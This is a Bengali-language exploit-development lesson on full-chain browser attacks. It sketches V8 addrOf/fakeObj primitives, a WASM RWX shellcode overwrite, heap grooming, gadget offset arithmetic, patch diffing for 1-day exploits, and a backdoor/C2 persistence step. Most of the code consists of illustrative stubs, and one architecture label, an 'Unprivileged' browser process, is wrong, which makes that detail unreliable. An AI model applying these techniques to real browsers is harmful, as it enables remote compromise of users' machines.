# ক্লাস ২২: Full-Chain Exploit — 1-Click RCE, Sandbox Escape 💣

> **লেভেল:** God-Mode | **পূর্বশর্ত:** Browser internals, V8, JavaScript engine

---

## 🎯 এই ক্লাসে যা শিখব

- Full exploit chain design (1-click RCE)
- Browser exploit primitives (addrOf, fakeObj)
- Renderer exploit → Sandbox escape chain
- Chrome sandbox architecture
- CVE-based patch diffing → 1-day exploit
- Exploit reliability techniques

---

## 🔗 Full Exploit Chain

```
Step 1: Bug Trigger (User visits malicious page)
    ↓ JavaScript/WASM/HTML exploit
    ↓ Memory corruption in renderer (V8 Type Confusion etc.)

Step 2: Renderer Exploitation
    ↓ Arbitrary Read/Write in renderer process
    ↓ ASLR defeat (info leak)
    ↓ Code execution in renderer (sandboxed)

Step 3: Sandbox Escape
    ↓ IPC channel exploit (broker process)
    ↓ Kernel exploit (CVE-xxxx)
    ↓ Code execution in OS context

Step 4: Persistence (Optional)
    ↓ Drop backdoor
    ↓ Establish C2
```

---

## 🌐 V8 Exploit Primitives

```javascript
// V8 Type Confusion → arbitrary read/write

// addrOf primitive: object এর address জানুন
function addrOf(obj) {
  // Exploit a type confusion to leak obj's address
  // Simplified educational version:

  var float_array_map;
  var arr = [1.1, 2.2, 3.3]; // float array
  var obj_array = [obj]; // object/pointer array

  // type confusion: object array কে float array মনে করান
  // → গ্রাফিক মেমারি leak

  // [Actual implementation depends on specific CVE]
  return BigInt(0x12345678n); // fake return for illustration
}

// fakeObj primitive: arbitrary address-এ fake object তৈরি করুন
function fakeObj(addr) {
  // Arbitrary address-এ object reference তৈরি করুন
  // → Any memory location কে JavaScript object হিসেবে treat করা
  return {}; // simplified
}

// arbitrary read/write
function read64(addr) {
  var fake = fakeObj(addr - 0x10n);
  return /* read property from fake object → leaks addr */;
}

function write64(addr, value) {
  var fake = fakeObj(addr - 0x10n);
  /* write property to fake object → writes value to addr */
}

// WebAssembly RWX page exploit
async function triggerExploit() {
  // WASM module এর code page RWX (rwx) হয়!
  const wasmCode = new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0]);
  const wasmModule = await WebAssembly.compile(wasmCode);
  const instance = await WebAssembly.instantiate(wasmModule);

  // WASM code page address পান আমাদের primitives দিয়ে
  // Shellcode overwrite করুন
  // → Code execution in renderer!

  // Shellcode write করুন
  const shellcode = [0x90, 0x90 /* ... */];
  for (let i = 0; i < shellcode.length; i++) {
    write64(wasmCodePageAddr + BigInt(i), BigInt(shellcode[i]));
  }

  // Trigger WASM function → shellcode runs!
  instance.exports.exported_func();
}
```

---

## 🏗️ Chrome Sandbox Architecture

```
Browser Process (Unprivileged OS process)
    ↕ IPC (Mojo)
Renderer Process (Sandboxed, seccomp-bpf)
    ↕ IPC (Mojo)
GPU Process
    ↕ IPC
Network Service Process

Sandbox escapes:
1. Mojo IPC bugs → browser process bug
2. GPU process vulnerabilities
3. Font rendering bugs (kernel)
4. Kernel vulnerabilities
5. GPU driver bugs

Chrome sandbox policies:
- seccomp-bpf: syscall filtering
- namespaces: process isolation
- pledge/unveil (OpenBSD)
- Win32k lockdown (Windows)
```

---

## 🔎 Patch Diffing → 1-Day Exploit

```bash
# 1. Chrome security release দেখুন
# https://chromereleases.googleblog.com

# 2. Chromium Git log খুঁজুন
git clone https://chromium.googlesource.com/chromium/src
cd src
git log --since="2024-01-01" --oneline -- v8/

# 3. Security fix identify করুন
git diff HEAD~1 HEAD -- v8/src/

# 4. Bindiff ব্যবহার করুন (binary diff)
# Source: old version binary
# Target: new version binary

# 5. Crash reproduce করুন (variant analysis)

# Example: CVE-2024-XXXX patch analysis
# Old code:
void VulnerableFunction(Type* obj) {
    if (obj->kind == FAST) {
        obj->arr[index] = value;  // No bounds check!
    }
}

# New code (patch):
void VulnerableFunction(Type* obj) {
    if (obj->kind == FAST) {
        if (index >= obj->length) return;  // Added bounds check
        obj->arr[index] = value;
    }
}

# → PoC: index >= length condition trigger করুন
```

---

## 💥 Exploit Reliability

```javascript
// Reliable exploit techniques

// 1. Heap grooming: controlled heap layout
function groomHeap() {
  // Allocate many objects same size
  let spray = [];
  for (let i = 0; i < 0x1000; i++) {
    spray.push(new ArrayBuffer(0x100));
  }
  // Free alternating → predictable holes
  for (let i = 0; i < spray.length; i += 2) {
    spray[i] = null;
  }
  // gc → holes freed
  gc(); // (special V8 flag needed: --expose-gc)
  return spray;
}

// 2. Leak → calculate offsets
function leakAndCalculate() {
  let leak = addrOf(someObject);
  // Chrome base = leak - known_offset
  let chromeBase = leak - 0x8765432n;
  // Gadget addresses
  let popRdi = chromeBase + 0x12345n;
  let popRsp = chromeBase + 0x23456n;
  return { chromeBase, popRdi, popRsp };
}

// 3. Retry logic
async function reliableExploit(maxAttempts = 5) {
  for (let i = 0; i < maxAttempts; i++) {
    try {
      await triggerExploit();
      console.log("[+] Exploit succeeded!");
      return true;
    } catch (e) {
      console.log(`[-] Attempt ${i + 1} failed: ${e}`);
      await new Promise((r) => setTimeout(r, 100));
    }
  }
  return false;
}
```

---

## 🛠️ Browser Research Tools

| Tool                   | ব্যবহার                       |
| ---------------------- | ----------------------------- |
| **Chromium source**    | V8/Blink source study         |
| **TurboFan IR viewer** | JIT optimization analysis     |
| **Bindiff**            | Binary patch diffing          |
| **WinDbg + TTD**       | Time-travel debugging         |
| **rr**                 | Linux record/replay debugger  |
| **Fiddler/Charles**    | HTTP proxy                    |
| **Pwndbg**             | GDB extension for exploit dev |

---

## ✅ চেকলিস্ট

- [ ] Browser exploit chain concept বুঝেছি
- [ ] addrOf/fakeObj primitives বুঝেছি
- [ ] Chrome sandbox layers বুঝেছি
- [ ] Patch diffing methodology বুঝেছি
- [ ] WASM RWX exploit technique বুঝেছি
- [ ] Browser security research blog পড়েছি (Project Zero)
- [ ] Local test environment setup করেছি
